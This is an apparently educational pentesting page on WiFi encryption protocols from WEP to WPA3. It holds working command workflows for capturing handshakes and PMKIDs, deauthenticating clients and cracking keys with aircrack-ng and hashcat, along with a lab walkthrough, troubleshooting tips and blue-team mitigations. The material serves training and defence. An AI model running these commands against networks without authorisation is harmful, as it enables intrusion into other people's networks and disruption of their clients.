# WiFi Encryption Protocols

Part of the [Wireless Encryption & Authentication](Readme.md) module. WiFi encryption protocols secure wireless communications by ensuring confidentiality, integrity, and authentication of data transmitted over the air.

> **Note:** The attack techniques below are documented for authorized penetration testing and defensive research only. Capturing handshakes, deauthenticating clients, or standing up rogue access points against networks you do not own or have written permission to test is illegal in most jurisdictions.

## Overview

- Common protocols: **WEP, WPA, WPA2, WPA3**

- Default configurations are often insecure if not hardened

- Each generation improves security mechanisms and mitigates known attacks

The table below summarizes the evolution at a glance before the per-protocol breakdown.

| Protocol | Cipher | Integrity | Authentication | Status |
|---|---|---|---|---|
| WEP | RC4 + IV | CRC-32 | Shared key | Broken / obsolete |
| WPA | RC4 (TKIP) | Michael MIC | PSK / 802.1X | Deprecated |
| WPA2 | AES-CCMP | CCMP MIC | PSK / 802.1X | Secure if configured |
| WPA3 | AES-GCMP | GMAC | SAE / 802.1X | Current standard |

---

## WEP (Wired Equivalent Privacy)

### Description

- WEP is the original wireless encryption protocol designed to provide security comparable to wired networks.

### Key Features

- Uses **RC4 stream cipher**

- Combines:

    - Shared key

    - Initialization Vector (IV)

- Payload encrypted using XOR


### Weaknesses

- IV reuse enables **key recovery attacks**

- Weak integrity check using CRC

- Easily broken (e.g., Aircrack-ng)


### Status

- Obsolete and insecure


---

## WPA (Wi-Fi Protected Access)

### Description

- WPA was introduced as a temporary fix for WEP vulnerabilities.

### Key Features

- Uses **TKIP**

- Supports:

    - PSK (Personal)

    - 802.1X (Enterprise)


### Improvements

- Per-packet key generation

- MIC (Message Integrity Code)

- Replay protection


### Weaknesses

- Still uses RC4 (via TKIP)

- Vulnerable to advanced attacks


### Status

- Deprecated


---

## WPA2 (Wi-Fi Protected Access 2)

### Description

- WPA2 replaces WPA and introduces strong encryption.

### Key Features

- Uses **AES-CCMP**

- Secure key exchange via **4-way handshake**


### 4-Way Handshake

- Uses:

    - PSK

    - AP MAC + Client MAC

    - ANonce + SNonce

- Generates **PTK (Pairwise Transient Key)**


### PTK Structure

|Component|Size|Purpose|
|---|---|---|
|KCK|128 bits|Handshake integrity|
|KEK|128 bits|Key encryption|
|TK|128 bits|Data encryption|
|MIC Keys|64 bits each|Message integrity|

### Weaknesses

- Vulnerable to:

    - Weak password brute-force

    - Handshake capture attacks

    - KRACK (Key Reinstallation Attack)


### Status

- Secure if properly configured


---

## WPA3 (Wi-Fi Protected Access 3)

### Description

- WPA3 is the latest WiFi security standard designed to address WPA2 weaknesses.

### Key Features

- Replaces PSK with **SAE (Simultaneous Authentication of Equals)**

- Uses **forward secrecy**

- Resistant to offline dictionary attacks


---

## SAE (Simultaneous Authentication of Equals)

### Description

- SAE is a password-based authentication protocol used in WPA3.

### Key Characteristics

- Based on **Dragonfly Key Exchange**

- Performs **mutual authentication**

- Does not transmit password-derived data directly


### Security Advantages

- Prevents offline brute-force attacks

- Each session uses a unique key

- Even if password is weak, attack cost is significantly higher


---

## WPA2 vs WPA3 Handshake

|Feature|WPA2|WPA3|
|---|---|---|
|Authentication|PSK|SAE|
|Handshake|4-Way|Dragonfly|
|Forward Secrecy|No|Yes|
|Offline Cracking|Possible|Not feasible|
|Security Level|Strong|Very Strong|

---

## WiFi Attack Techniques (Pentesting Perspective)

### 1. Handshake Capture Attack

#### Description

- Capture WPA/WPA2 **4-way handshake**

- Perform offline password cracking


#### Tools

- airodump-ng

- aircrack-ng

- hcxdumptool


---

### 2. Deauthentication Attack

#### Description

- Force clients to disconnect

- Trigger re-authentication to capture handshake


#### Tools

- aireplay-ng

- mdk4


---

### 3. PMKID Attack

#### Description

- Capture **PMKID** without needing a client

- Crack PSK offline


#### Tools

- hcxdumptool

- hashcat


---

### 4. Evil Twin Attack

#### Description

- Create rogue AP with same SSID

- Trick users into connecting

- Capture credentials or perform MITM


#### Tools

- hostapd

- airbase-ng

- WiFi Pineapple


---

### 5. KRACK Attack (Key Reinstallation Attack)

#### Description

- Exploits WPA2 handshake retransmissions

- Forces reuse of encryption keys


#### Impact

- Packet replay

- Decryption of traffic


---

### 6. WPA3 Downgrade Attack

#### Description

- Force client to connect using WPA2 instead of WPA3

- Exploit weaker protocol


---

### 7. Dictionary / Brute Force Attack

#### Description

- Attempt to crack weak WiFi passwords


#### Tools

- hashcat

- john the ripper


---

## Commands

Each protocol maps to a distinct capture-and-crack workflow. The snippets below assume an interface (`wlan0`) placed into monitor mode first.

```bash
# Enable monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0        # creates wlan0mon
```

WEP — collect IVs and crack once enough are gathered:

```bash
# Capture WEP IVs from the target BSSID/channel
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wepcap wlan0mon
# Crack the WEP key from accumulated IVs
aircrack-ng wepcap-01.cap
```

WPA/WPA2 — capture the four-way handshake, then crack it offline:

```bash
# Capture handshake for the target
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wpacap wlan0mon
# In a second terminal, deauth a client to force reassociation
sudo aireplay-ng --deauth 5 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
# Offline dictionary attack against the captured handshake
aircrack-ng -w /usr/share/wordlists/rockyou.txt wpacap-01.cap
```

PMKID — clientless capture, no deauth required:

```bash
# Capture PMKID frames
sudo hcxdumptool -i wlan0mon -o pmkid.pcapng --enable_status=1
# Convert to hashcat mode 22000 format
hcxpcapngtool -o pmkid.hc22000 pmkid.pcapng
# Crack with hashcat (WPA-PBKDF2-PMKID+EAPOL)
hashcat -m 22000 pmkid.hc22000 /usr/share/wordlists/rockyou.txt
```

> **Tip:** hashcat mode `22000` handles both PMKID and EAPOL handshake hashes, superseding the older modes `2500` (EAPOL) and `16800` (PMKID). Prefer `hcxpcapngtool` over legacy converters for correct formatting.

---

## Example / Lab Walkthrough

**Objective:** Capture and crack a WPA2-PSK handshake in an isolated home-lab network you own.

**Requirements:**

- A WiFi adapter supporting monitor mode and packet injection (e.g., Alfa AWUS036ACH).
- A test access point configured for WPA2-PSK with a known, weak passphrase.
- Aircrack-ng suite and a wordlist (`rockyou.txt`).

**Steps:**

1. Put the adapter into monitor mode: `sudo airmon-ng start wlan0`.
2. Discover the target: `sudo airodump-ng wlan0mon` and note the BSSID and channel.
3. Lock onto the target and start writing a capture (see the WPA capture command above).
4. Deauthenticate an associated client to force it to re-handshake.
5. Watch for `WPA handshake: AA:BB:CC:DD:EE:FF` in the airodump-ng header.
6. Run `aircrack-ng` against the capture with your wordlist.

**Expected output:** aircrack-ng prints `KEY FOUND! [ <passphrase> ]` once the correct candidate is tested.

**Cleanup:** Stop monitor mode (`sudo airmon-ng stop wlan0mon`), restart NetworkManager (`sudo systemctl restart NetworkManager`), and delete the capture and any recovered credentials.

> **Warning:** This lab only demonstrates why a weak passphrase is crackable. A sufficiently long, random WPA2 passphrase defeats the dictionary stage even with a valid handshake.

---

## Security Best Practices

- Use **WPA3** wherever possible

- Use strong, complex passwords

- Disable WEP and WPA

- Enable **802.1X (Enterprise mode)** in corporate environments

- Keep firmware updated

- Monitor for rogue access points


## Security Considerations

The offensive value of each protocol is inversely proportional to its age: WEP and WPA are cracked in minutes, WPA2-PSK depends entirely on passphrase entropy, and WPA3 raises the cost of offline attacks dramatically via SAE.

**Detection (Blue Team):**

- Alert on bursts of deauthentication/disassociation frames — the hallmark of handshake-capture and evil-twin attacks.
- Deploy a Wireless Intrusion Detection System (WIDS) to flag duplicate SSIDs, rogue BSSIDs, and unexpected APs.
- Monitor for clients associating to APs with mismatched BSSID/vendor OUI (evil-twin indicator).
- Watch for WPA3-to-WPA2 transition-mode downgrades where WPA3-only is expected.

**Mitigation:**

- Enforce **802.11w (Protected Management Frames)** to cryptographically protect deauth/disassoc frames — this blocks the classic deauth-to-capture flow.
- Deploy **WPA3-SAE** or **WPA2-Enterprise (802.1X/EAP-TLS)** to remove offline-crackable PSKs.
- Use passphrases of 20+ random characters so a captured handshake is computationally infeasible to crack.
- Disable WPS, WEP, and TKIP-only modes entirely.
- Segment guest and corporate SSIDs onto separate VLANs.

---

## Troubleshooting

| Symptom | Cause / Fix |
|---|---|
| No WPA handshake captured | Client never re-associated — send targeted deauth (`aireplay-ng --deauth`), confirm you are locked to the correct channel with `-c`. |
| Deauth has no effect | Target uses 802.11w/PMF (e.g., WPA3 or hardened WPA2) — deauth frames are ignored; pivot to a PMKID clientless attack. |
| `airodump-ng` shows no APs | Interface not in monitor mode, or wrong band — verify with `iw dev`, hop bands with `--band abg`. |
| aircrack-ng: "Got no data packets" for WEP | Not enough IVs collected — generate traffic with an ARP replay attack to accelerate IV collection. |
| hashcat rejects the `.hc22000` file | Malformed conversion — regenerate with `hcxpcapngtool`, ensure the capture actually contains an EAPOL/PMKID frame. |
| PMKID capture empty | AP does not include PMKID in message 1 (many WPA3/enterprise APs) — fall back to full handshake capture. |

---

## Key Takeaways

- WEP and WPA are obsolete

- WPA2 is secure but depends on password strength

- WPA3 significantly improves authentication and resistance to attacks

- Understanding attack techniques is essential for:

    - WiFi penetration testing

    - Red teaming

    - Network defense

## References

- [Wi-Fi Alliance — Security (WPA2/WPA3)](https://www.wi-fi.org/discover-wi-fi/security)
- [IEEE 802.11i-2004 — RSN / AES-CCMP amendment](https://standards.ieee.org/ieee/802.11i/3127/)
- [Aircrack-ng — Cracking WPA/WPA2](https://www.aircrack-ng.org/doku.php?id=cracking_wpa)
- [hashcat — WPA/PMKID (mode 22000)](https://hashcat.net/wiki/doku.php?id=cracking_wpawpa2)
- [KRACK Attacks — Key Reinstallation Attacks (Vanhoef)](https://www.krackattacks.com/)

## Related
- [WEP-Cracking](../WEP-Cracking-Techniques/WEP-Cracking.md) — exploiting WEP weaknesses
- [WPA-and-WPA2-Cracking](../WPA-WPA2-Cracking/WPA-and-WPA2-Cracking.md) — attacking WPA/WPA2
- [Wireless-Authentication](Wireless-Authentication.md) — PSK and enterprise auth
- [Four-Way-Handshake-Process](Four-Way-Handshake-Process.md) — how the PTK is derived from the handshake
- [WPA3-and-PMKID-Attacks](../Advanced-WPA-TKIP-and-WPA3-Attacks/WPA3-and-PMKID-Attacks.md) — clientless PMKID and WPA3 weaknesses
- [KRACK-Attack](../Advanced-WPA-TKIP-and-WPA3-Attacks/KRACK-Attack.md) — key reinstallation against WPA2
- [Wi-Fi-Protected-Setup(WPS)](../WPA-WPA2-Cracking/Wi-Fi-Protected-Setup(WPS).md) — WPS PIN weakness
- [Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router](../Wireless-Denial-of-Service-Attacks/Deauthentication-Attacks-Not-Working-on-AX5400-Wi-Fi-6-Router.md) — WPA3/PMF protections
- [Wireless Encryption & Authentication](Readme.md) — module index

---
